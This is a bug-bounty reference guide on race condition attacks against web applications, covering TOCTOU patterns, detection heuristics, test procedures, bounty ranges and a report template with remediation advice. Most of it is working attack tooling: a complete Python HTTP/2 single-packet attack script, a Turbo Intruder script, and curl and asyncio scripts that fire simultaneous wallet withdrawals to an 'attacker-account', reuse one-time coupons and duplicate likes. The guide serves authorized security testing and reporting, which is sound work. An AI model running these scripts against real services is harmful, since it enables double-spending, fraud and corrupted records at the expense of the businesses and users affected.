# Race Condition Patterns - Complete Reference

## Overview

Race condition vulnerabilities occur when an application's behavior depends on the sequence or timing of concurrent operations. In web applications, this typically manifests as Time-of-Check to Time-of-Use (TOCTOU) flaws where state validation and state modification are not atomic.

**Bounty Range**: $1,000 - $25,000+ (financial impact races regularly earn $10,000+)

---

## 1. Attack Patterns

### 1.1 TOCTOU (Time-of-Check to Time-of-Use)

**Pattern**: Application checks a condition, then performs an action assuming the condition still holds.

```
Thread 1 (legitimate):     CHECK balance >= 100  →  DEDUCT 100  →  TRANSFER
Thread 2 (race attack):    CHECK balance >= 100  →  DEDUCT 100  →  TRANSFER
                           ↑ Both see balance=100, both succeed, net result: -100
```

**Common Targets**:
- Balance/credit deductions
- Coupon/promo code redemption
- Inventory/stock decrements
- Vote/like counters
- Rate limit counters
- One-time-use tokens

### 1.2 Double Spend / Balance Race

```http
# Target: POST /api/wallet/withdraw
# User has $100 balance
# Goal: withdraw $100 twice

POST /api/wallet/withdraw HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"amount": 100, "destination": "attacker_account"}

# Send 20-50 of these simultaneously
# If backend: balance = get_balance(user) → if balance >= amount → balance -= amount
# Without locking, multiple threads read balance=100 before any deduct
```

### 1.3 Coupon/Promo Code Double Redemption

```http
# One-time use coupon code
POST /api/cart/apply-coupon HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"code": "SAVE50", "cart_id": "cart-123"}

# Race: apply same coupon simultaneously to get discount applied multiple times
# Or: apply to multiple carts simultaneously
```

### 1.4 Like/Vote Duplication

```http
# Like a post (should be idempotent)
POST /api/posts/456/like HTTP/1.1
Authorization: Bearer <token>

# Race: send 100 simultaneous like requests
# If backend checks "has user liked?" then inserts, race window exists
# Result: post has 100 likes from same user
```

### 1.5 File Upload Race

```http
# Upload file, then validate
POST /api/upload HTTP/1.1
Content-Type: multipart/form-data

# File is written to disk → validation check → delete if invalid
# Race: access file between write and validation
# Window: GET /uploads/temp/malicious.php before it's deleted
```

### 1.6 Invitation/Registration Race

```http
# Invite user to organization (one invite per email)
POST /api/org/invite HTTP/1.1
Content-Type: application/json
{"email": "user@example.com", "role": "admin"}

# Race: send multiple invites simultaneously
# Result: user gets multiple admin roles or duplicate accounts created
```

### 1.7 Inventory Race (E-commerce)

```http
# Purchase last item in stock (quantity: 1)
POST /api/orders HTTP/1.1
Content-Type: application/json
{
  "product_id": "limited-item-001",
  "quantity": 1
}

# Race: 50 simultaneous purchase requests
# If: stock = get_stock(product) → if stock >= 1 → stock -= 1
# Multiple threads read stock=1, all proceed, oversell occurs
```

---

## 2. HTTP/2 Single-Packet Attack

### 2.1 Theory

HTTP/2 multiplexes multiple requests over a single TCP connection. By carefully constructing a single TCP packet containing multiple HTTP/2 frames, all requests arrive at the server simultaneously, eliminating network jitter and maximizing race window exploitation.

**Key Advantage**: Traditional race conditions require network-level timing luck. Single-packet attack removes this variable entirely.

### 2.2 Python Implementation (h2 library)

```python
#!/usr/bin/env python3
"""HTTP/2 Single-Packet Race Condition Attack"""

import socket
import ssl
import h2.connection
import h2.config
import h2.events
import json
import sys

def single_packet_attack(host, port, path, method, headers_list, bodies, num_requests=20):
    """
    Send multiple HTTP/2 requests in a single TCP packet.

    Args:
        host: Target hostname
        port: Target port (usually 443)
        path: URL path
        method: HTTP method
        headers_list: List of header dicts (one per request, or single dict for all)
        bodies: List of request bodies (one per request, or single body for all)
        num_requests: Number of concurrent requests
    """

    # Create SSL context
    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(['h2'])

    # Connect
    sock = socket.create_connection((host, port))
    sock = ctx.wrap_socket(sock, server_hostname=host)

    # Verify HTTP/2
    assert sock.selected_alpn_protocol() == 'h2', "Server does not support HTTP/2"

    # Initialize HTTP/2 connection
    config = h2.config.H2Configuration(client_side=True)
    conn = h2.connection.H2Connection(config=config)
    conn.initiate_connection()
    sock.sendall(conn.data_to_send())

    # Read server settings
    data = sock.recv(65535)
    events = conn.receive_data(data)
    sock.sendall(conn.data_to_send())

    # Prepare all requests (but don't send yet)
    stream_ids = []

    for i in range(num_requests):
        # Get headers for this request
        if isinstance(headers_list, list) and len(headers_list) > i:
            extra_headers = headers_list[i]
        elif isinstance(headers_list, dict):
            extra_headers = headers_list
        else:
            extra_headers = headers_list[0] if headers_list else {}

        # Get body for this request
        if isinstance(bodies, list) and len(bodies) > i:
            body = bodies[i]
        elif isinstance(bodies, str):
            body = bodies
        else:
            body = bodies[0] if bodies else None

        # Build headers
        h2_headers = [
            (':method', method),
            (':path', path),
            (':authority', host),
            (':scheme', 'https'),
        ]
        for k, v in extra_headers.items():
            h2_headers.append((k.lower(), v))

        # Send headers with END_HEADERS but NOT END_STREAM (if body exists)
        stream_id = conn.get_next_available_stream_id()
        stream_ids.append(stream_id)

        if body:
            conn.send_headers(stream_id, h2_headers, end_stream=False)
        else:
            conn.send_headers(stream_id, h2_headers, end_stream=True)

    # Send all headers in one packet
    sock.sendall(conn.data_to_send())

    # Now send all bodies at once (this is the critical single-packet moment)
    for i, stream_id in enumerate(stream_ids):
        if isinstance(bodies, list) and len(bodies) > i:
            body = bodies[i]
        elif isinstance(bodies, str):
            body = bodies
        else:
            body = bodies[0] if bodies else None

        if body:
            body_bytes = body.encode() if isinstance(body, str) else body
            conn.send_data(stream_id, body_bytes, end_stream=True)

    # Send all body data in single packet
    sock.sendall(conn.data_to_send())

    # Collect responses
    responses = {}
    while len(responses) < num_requests:
        data = sock.recv(65535)
        if not data:
            break
        events = conn.receive_data(data)
        for event in events:
            if isinstance(event, h2.events.ResponseReceived):
                responses.setdefault(event.stream_id, {'headers': {}, 'body': b''})
                for k, v in event.headers:
                    responses[event.stream_id]['headers'][k.decode()] = v.decode()
            elif isinstance(event, h2.events.DataReceived):
                responses.setdefault(event.stream_id, {'headers': {}, 'body': b''})
                responses[event.stream_id]['body'] += event.data
                conn.acknowledge_received_data(event.flow_controlled_length, event.stream_id)
            elif isinstance(event, h2.events.StreamEnded):
                pass
        sock.sendall(conn.data_to_send())

    sock.close()

    # Print results
    for stream_id in sorted(responses.keys()):
        resp = responses[stream_id]
        status = resp['headers'].get(':status', 'unknown')
        body = resp['body'].decode('utf-8', errors='replace')
        print(f"Stream {stream_id}: status={status} body_length={len(body)}")
        if len(body) < 500:
            print(f"  Body: {body}")
        print()

    return responses


# ============ Example Usage ============

if __name__ == '__main__':
    # Example: Double-spend attack on wallet withdrawal
    TARGET_HOST = "target.com"
    TARGET_PORT = 443
    TARGET_PATH = "/api/wallet/withdraw"

    auth_token = "Bearer eyJ..."
    headers = {
        "authorization": auth_token,
        "content-type": "application/json",
    }
    body = json.dumps({"amount": 100, "destination": "attacker-account"})

    print("[*] Sending 20 simultaneous withdrawal requests...")
    responses = single_packet_attack(
        host=TARGET_HOST,
        port=TARGET_PORT,
        path=TARGET_PATH,
        method="POST",
        headers_list=headers,
        bodies=body,
        num_requests=20
    )

    # Count successes
    successes = sum(1 for r in responses.values()
                    if r['headers'].get(':status') == '200')
    print(f"\n[*] Successful withdrawals: {successes} / 20")
    if successes > 1:
        print("[!] RACE CONDITION CONFIRMED - Multiple withdrawals succeeded!")
```

### 2.3 Turbo Intruder (Burp Suite) Implementation

```python
# Turbo Intruder script for race condition testing
# Load this in Burp Suite > Extensions > Turbo Intruder

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=1,
                          requestsPerConnection=50,
                          pipeline=False)

    # Queue all requests
    for i in range(20):
        engine.queue(target.req, gate='race1')

    # Open the gate - sends all requests simultaneously
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

**Request template for Turbo Intruder**:
```http
POST /api/wallet/withdraw HTTP/2
Host: target.com
Authorization: Bearer eyJ...
Content-Type: application/json
Content-Length: 52

{"amount": 100, "destination": "attacker-account"}
```

### 2.4 curl Parallel Implementation

```bash
#!/bin/bash
# Simple race condition test using curl parallel requests
# Less precise than HTTP/2 single-packet but useful for quick testing

TARGET="https://target.com/api/wallet/withdraw"
TOKEN="Bearer eyJ..."
BODY='{"amount": 100, "destination": "attacker"}'
NUM_REQUESTS=20

echo "[*] Sending $NUM_REQUESTS parallel requests..."

# Method 1: GNU Parallel
seq $NUM_REQUESTS | parallel -j $NUM_REQUESTS \
  "curl -s -o /dev/null -w 'Request {}: %{http_code}\n' \
  -X POST '$TARGET' \
  -H 'Authorization: $TOKEN' \
  -H 'Content-Type: application/json' \
  -d '$BODY'"

# Method 2: Background processes with barrier
echo "[*] Method 2: Background processes"

# Create a named pipe as a barrier
BARRIER=$(mktemp -u)
mkfifo "$BARRIER"

for i in $(seq $NUM_REQUESTS); do
  (
    # Wait for barrier signal
    read < "$BARRIER"
    curl -s -o "/tmp/race_$i.txt" -w "%{http_code}" \
      -X POST "$TARGET" \
      -H "Authorization: $TOKEN" \
      -H "Content-Type: application/json" \
      -d "$BODY"
  ) &
done

# Small delay to ensure all processes are waiting
sleep 0.5

# Open barrier - all requests fire simultaneously
for i in $(seq $NUM_REQUESTS); do
  echo "go" > "$BARRIER" &
done

wait
rm -f "$BARRIER"

# Check results
echo "[*] Results:"
for i in $(seq $NUM_REQUESTS); do
  echo "Request $i: $(cat /tmp/race_$i.txt 2>/dev/null)"
done
```

### 2.5 Python asyncio Implementation

```python
#!/usr/bin/env python3
"""Race condition test using asyncio + aiohttp"""

import asyncio
import aiohttp
import json

async def send_request(session, url, headers, body, request_id, barrier):
    """Send a single request after barrier is released."""
    await barrier.wait()
    try:
        async with session.post(url, headers=headers, json=body) as resp:
            response_body = await resp.text()
            return {
                'id': request_id,
                'status': resp.status,
                'body': response_body[:200]
            }
    except Exception as e:
        return {'id': request_id, 'error': str(e)}

async def race_attack(url, headers, body, num_requests=20):
    """Launch race condition attack with barrier synchronization."""
    barrier = asyncio.Barrier(num_requests)

    connector = aiohttp.TCPConnector(limit=num_requests, force_close=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        # Pre-warm connections
        for _ in range(num_requests):
            try:
                async with session.options(url, headers=headers):
                    pass
            except:
                pass

        # Launch all requests
        tasks = [
            send_request(session, url, headers, body, i, barrier)
            for i in range(num_requests)
        ]
        results = await asyncio.gather(*tasks)

    # Analyze results
    successes = [r for r in results if r.get('status') == 200]
    print(f"Total requests: {num_requests}")
    print(f"Successful (200): {len(successes)}")
    print(f"Other: {num_requests - len(successes)}")

    for r in results:
        print(f"  Request {r.get('id')}: {r.get('status', 'ERROR')} - {r.get('body', r.get('error', ''))[:100]}")

    if len(successes) > 1:
        print("\n[!] RACE CONDITION LIKELY - Multiple successes detected!")

    return results

if __name__ == '__main__':
    asyncio.run(race_attack(
        url="https://target.com/api/wallet/withdraw",
        headers={
            "Authorization": "Bearer eyJ...",
            "Content-Type": "application/json"
        },
        body={"amount": 100, "destination": "attacker"},
        num_requests=20
    ))
```

---

## 3. Detection Logic

### 3.1 Identifying Race-Prone Endpoints

```
1. STATE-CHANGING ENDPOINTS
   ├── HTTP Methods: POST, PUT, PATCH, DELETE
   ├── Financial operations: /transfer, /withdraw, /purchase, /pay
   ├── Counter operations: /like, /vote, /upvote, /follow
   ├── Inventory operations: /order, /reserve, /book, /checkout
   ├── One-time operations: /redeem, /activate, /verify, /claim
   └── Account operations: /register, /invite, /join

2. INDICATORS OF RACE-PRONE LOGIC
   ├── Request contains: amount, quantity, count, credits, points, balance
   ├── Response contains: "remaining", "balance", "stock", "available"
   ├── Business logic: "one per user", "limited quantity", "first come first served"
   ├── Error message: "already used", "already redeemed", "out of stock"
   └── Idempotency key parameter present (they know about the risk)

3. IDEMPOTENCY CHECK
   ├── Send same request twice sequentially
   ├── If second request succeeds with same effect → NOT idempotent → race-prone
   └── If second request returns error/no-op → idempotent → still test with concurrency
```

### 3.2 Automated Race Condition Scanner

```python
#!/usr/bin/env python3
"""Automated race condition endpoint scanner"""

import re

# Patterns indicating race-prone endpoints
RACE_INDICATORS = {
    'path_patterns': [
        r'/withdraw', r'/transfer', r'/send',
        r'/purchase', r'/buy', r'/order', r'/checkout',
        r'/redeem', r'/claim', r'/activate',
        r'/like', r'/upvote', r'/vote', r'/follow',
        r'/apply.*coupon', r'/apply.*promo',
        r'/invite', r'/register',
        r'/upload',
        r'/reserve', r'/book',
    ],
    'body_patterns': [
        r'"amount"', r'"quantity"', r'"count"',
        r'"credits"', r'"points"', r'"balance"',
        r'"coupon"', r'"promo_code"', r'"code"',
    ],
    'response_patterns': [
        r'"remaining"', r'"balance"', r'"stock"',
        r'"available"', r'"used"', r'"redeemed"',
    ]
}

def assess_race_risk(method, path, request_body, response_body):
    """Score an endpoint for race condition risk."""
    score = 0
    reasons = []

    # Only state-changing methods
    if method not in ('POST', 'PUT', 'PATCH', 'DELETE'):
        return 0, []

    # Check path patterns
    for pattern in RACE_INDICATORS['path_patterns']:
        if re.search(pattern, path, re.IGNORECASE):
            score += 3
            reasons.append(f"Path matches: {pattern}")

    # Check request body
    if request_body:
        for pattern in RACE_INDICATORS['body_patterns']:
            if re.search(pattern, request_body, re.IGNORECASE):
                score += 2
                reasons.append(f"Body contains: {pattern}")

    # Check response body
    if response_body:
        for pattern in RACE_INDICATORS['response_patterns']:
            if re.search(pattern, response_body, re.IGNORECASE):
                score += 1
                reasons.append(f"Response contains: {pattern}")

    return score, reasons
```

---

## 4. Test Procedures

### 4.1 Standard Race Condition Test Flow

```
PREPARATION
├── 1. Identify target endpoint (state-changing operation)
├── 2. Create test account with known initial state
├── 3. Record initial state (balance, count, inventory)
├── 4. Determine success criteria
└── 5. Prepare concurrent requests

EXECUTION
├── 1. Send N concurrent requests (N=20 minimum)
│   ├── HTTP/2 single-packet (preferred)
│   ├── Turbo Intruder (Burp Suite)
│   └── asyncio/parallel curl (fallback)
├── 2. Record all responses (status codes, bodies)
└── 3. Wait 2-3 seconds for async processing

VERIFICATION
├── 1. Check final state vs expected state
│   ├── Balance: should be initial - amount (not initial - N*amount)
│   ├── Counter: should be +1 (not +N)
│   ├── Inventory: should be -1 (not -N)
│   └── Coupon: should be used once (not N times)
├── 2. Count successful responses (200 OK)
│   ├── Expected: 1 success, N-1 failures
│   └── Vulnerable: >1 success
└── 3. Check for inconsistent state

REPORTING
├── 1. Document initial state
├── 2. Document requests sent
├── 3. Document responses received
├── 4. Document final state
└── 5. Calculate financial/business impact
```

### 4.2 Specific Test Cases

#### Test: Double Spend on Withdrawal

```bash
#!/bin/bash
# Pre-condition: account has exactly $100

# 1. Check initial balance
echo "=== Initial Balance ==="
curl -s -H "Authorization: Bearer $TOKEN" \
  https://target.com/api/wallet/balance | jq .

# 2. Run race attack (using Python script from section 2.2)
python3 race_attack.py \
  --url "https://target.com/api/wallet/withdraw" \
  --method POST \
  --body '{"amount": 100, "destination": "test"}' \
  --token "$TOKEN" \
  --concurrent 20

# 3. Check final balance
echo "=== Final Balance ==="
curl -s -H "Authorization: Bearer $TOKEN" \
  https://target.com/api/wallet/balance | jq .

# 4. Check transaction history
echo "=== Transaction History ==="
curl -s -H "Authorization: Bearer $TOKEN" \
  https://target.com/api/wallet/transactions | jq .

# Expected (secure):   balance = 0, transactions = 1
# Vulnerable:          balance = -100 (or 0 with 2 transactions)
```

#### Test: Coupon Double Redemption

```bash
#!/bin/bash
# Pre-condition: coupon "SAVE50" is one-time use

# 1. Create multiple carts (or use same cart)
CART_ID=$(curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"items": [{"id": "product-1", "qty": 1}]}' \
  https://target.com/api/cart | jq -r '.cart_id')

echo "Cart: $CART_ID"

# 2. Apply coupon in race
for i in $(seq 20); do
  curl -s -X POST \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"code\": \"SAVE50\", \"cart_id\": \"$CART_ID\"}" \
    https://target.com/api/cart/apply-coupon &
done
wait

# 3. Check cart total
echo "=== Cart After Race ==="
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.com/api/cart/$CART_ID" | jq .

# Vulnerable if: discount applied multiple times
```

#### Test: Like/Vote Duplication

```bash
#!/bin/bash
POST_ID="456"

# 1. Check initial like count
echo "=== Initial ==="
curl -s "https://target.com/api/posts/$POST_ID" | jq '.likes_count'

# 2. Send concurrent likes
for i in $(seq 50); do
  curl -s -X POST \
    -H "Authorization: Bearer $TOKEN" \
    "https://target.com/api/posts/$POST_ID/like" &
done
wait

# 3. Check final like count
echo "=== After Race ==="
curl -s "https://target.com/api/posts/$POST_ID" | jq '.likes_count'

# Vulnerable if: likes_count > initial + 1
```

---

## 5. Success Criteria

| Scenario | Expected (Secure) | Vulnerable |
|---|---|---|
| Withdraw $100 (balance $100) x20 | 1 success, 19 failures, balance = $0 | >1 success, balance < $0 |
| Redeem one-time coupon x20 | 1 success, 19 "already used" | >1 success, multiple discounts |
| Like post x50 | 1 like added | >1 likes from same user |
| Purchase last item x20 | 1 success, 19 "out of stock" | >1 success, negative inventory |
| Register with same email x10 | 1 account created | Multiple accounts created |
| Claim reward x20 | 1 reward claimed | Multiple rewards claimed |

---

## 6. Bounty Ranges

| Impact | Typical Bounty | Example |
|---|---|---|
| Financial: double-spend money | $5,000 - $25,000 | Withdraw more than balance |
| Financial: discount abuse | $2,000 - $10,000 | Multiple coupon applications |
| Data integrity: duplicate records | $1,000 - $5,000 | Duplicate votes, likes |
| Inventory: oversell | $2,000 - $10,000 | Purchase beyond stock |
| Business logic: bypass limits | $1,000 - $8,000 | Exceed rate limits, quotas |
| Account: duplicate registration | $500 - $3,000 | Create duplicate accounts |

**Factors that increase bounty**:
- Direct financial impact (can steal money)
- Large scale exploitation potential
- Automation difficulty (shows sophistication)
- HTTP/2 single-packet technique used (demonstrates real-world exploitability)

---

## 7. False Positive Prevention

```
COMMON FALSE POSITIVES:
1. Idempotent operations: Server returns 200 but operation only executes once
   → Always verify final state, not just response codes

2. Eventual consistency: Final state is correct after a delay
   → Wait 5-10 seconds before verifying final state

3. Queue-based processing: Requests queued and processed serially
   → Check if all operations were actually processed

4. Optimistic locking with retry: Server retries failed operations
   → Check if the total is correct despite multiple 200s

VERIFICATION CHECKLIST:
□ Verified initial state before test
□ Confirmed response codes (multiple 200s)
□ Verified final state after test (waited for async processing)
□ Final state is inconsistent with expected single-operation result
□ Repeated test 3+ times for consistency
□ Ruled out eventual consistency (waited sufficient time)
```

---

## 8. Report Template

```
Title: Race Condition in [endpoint] Allows [double spend / duplicate operation]

## Summary
A race condition vulnerability in [endpoint] allows an attacker to [impact]
by sending concurrent requests. Using HTTP/2 single-packet attack technique,
the race window can be reliably exploited.

## Severity
[High/Critical] - CVSS: X.X

## Steps to Reproduce
1. Create account with initial state: [describe state]
2. Prepare [N] identical requests to [endpoint]:
   [HTTP request example]
3. Send all requests simultaneously using [technique]
4. Verify final state:
   - Expected: [expected state]
   - Actual: [observed state]

## Impact
- Financial impact: $X per exploitation
- Scalability: can be automated for continuous exploitation
- Affected users: all users with [feature]

## Proof of Concept
[Include Python/curl script]

## Remediation
- Implement database-level locking (SELECT FOR UPDATE)
- Use optimistic locking with version numbers
- Implement idempotency keys
- Use atomic operations (e.g., UPDATE balance = balance - 100 WHERE balance >= 100)
- Add rate limiting per-operation
```
